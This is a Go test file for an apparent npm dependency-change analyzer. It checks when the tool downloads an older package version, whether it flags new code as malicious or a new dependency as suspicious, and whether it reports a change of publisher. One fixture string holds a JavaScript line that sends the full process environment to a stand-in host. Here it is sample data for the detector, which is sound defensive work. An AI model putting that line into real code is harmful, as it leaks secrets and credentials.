package analyze

import (
	"archive/tar"
	"bytes"
	"compress/gzip"
	"context"
	"net/http"
	"net/http/httptest"
	"strings"
	"sync"
	"testing"

	"github.com/abdulbaset-ks/depdelta/internal/inspect"
	"github.com/abdulbaset-ks/depdelta/internal/lockfile"
	"github.com/abdulbaset-ks/depdelta/internal/registry"
)

// The replaced version is downloaded only when it can change the verdict,
// but who published it is always looked up.
func TestReplacedVersionOnlyWhenNeeded(t *testing.T) {
	const network = "require('https').get('https://x.example/' + JSON.stringify(process.env));\n"
	for _, tc := range []struct {
		name, oldJS, newJS, newManifest string
		needed                          bool
		want                            inspect.Level
	}{
		{"harmless", "a()", "b()", `{"version":"1.0.1"}`, false, inspect.Clean},
		{"known behavior", network, network, `{"version":"1.0.1"}`, true, inspect.Clean},
		{"new behavior", "a()", network, `{"version":"1.0.1"}`, true, inspect.Malicious},
		{"new dependency", "a()", "require('zz-unknown')", `{"version":"1.0.1","dependencies":{"zz-unknown":"1"}}`, true, inspect.Suspicious},
	} {
		t.Run(tc.name, func(t *testing.T) {
			var mu sync.Mutex
			asked := map[string]bool{}
			srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
				mu.Lock()
				asked[r.URL.Path] = true
				mu.Unlock()
				old := strings.Contains(r.URL.Path, "1.0.0")
				if !strings.HasSuffix(r.URL.Path, ".tgz") {
					user := "new"
					if old {
						user = "old"
					}
					w.Write([]byte(`{"_npmUser":{"name":"` + user + `"},"dist":{"tarball":"http://` + r.Host + r.URL.Path + `.tgz"}}`))
					return
				}
				files := [][2]string{{"package/package.json", tc.newManifest}, {"package/index.js", tc.newJS}}
				if old {
					files = [][2]string{{"package/package.json", `{"version":"1.0.0"}`}, {"package/index.js", tc.oldJS}}
				}
				var buf bytes.Buffer
				gz := gzip.NewWriter(&buf)
				tw := tar.NewWriter(gz)
				for _, f := range files {
					_ = tw.WriteHeader(&tar.Header{Name: f[0], Mode: 0o644, Size: int64(len(f[1]))})
					_, _ = tw.Write([]byte(f[1]))
				}
				tw.Close()
				gz.Close()
				w.Write(buf.Bytes())
			}))
			defer srv.Close()
			lock := func(v string) *lockfile.Lockfile {
				return &lockfile.Lockfile{Path: "package-lock.json", Format: lockfile.FormatNpm, Ecosystem: lockfile.Npm,
					Packages: []lockfile.Package{{Name: "zz-pkg", Version: v, Ecosystem: lockfile.Npm}}}
			}
			reg := &registry.Client{NpmURL: srv.URL, HTTP: registry.NewClient().HTTP}
			res, err := Run(context.Background(), []Input{{Before: lock("1.0.0"), After: lock("1.0.1")}}, Options{Registry: reg})
			if err != nil {
				t.Fatal(err)
			}
			c := res.Files[0].Changes[0]
			if got := asked["/zz-pkg/1.0.0.tgz"]; got != tc.needed {
				t.Errorf("old archive downloaded: %v, want %v", got, tc.needed)
			}
			level := inspect.Clean
			if c.Inspection != nil {
				level = c.Inspection.Level
			}
			if level != tc.want || len(c.NotInspected) > 0 {
				t.Errorf("verdict %v, not inspected %v, want %v", level, c.NotInspected, tc.want)
			}
			if !c.HasFlag(FlagNewPublisher) {
				t.Error("the change of publisher is not reported")
			}
		})
	}
}
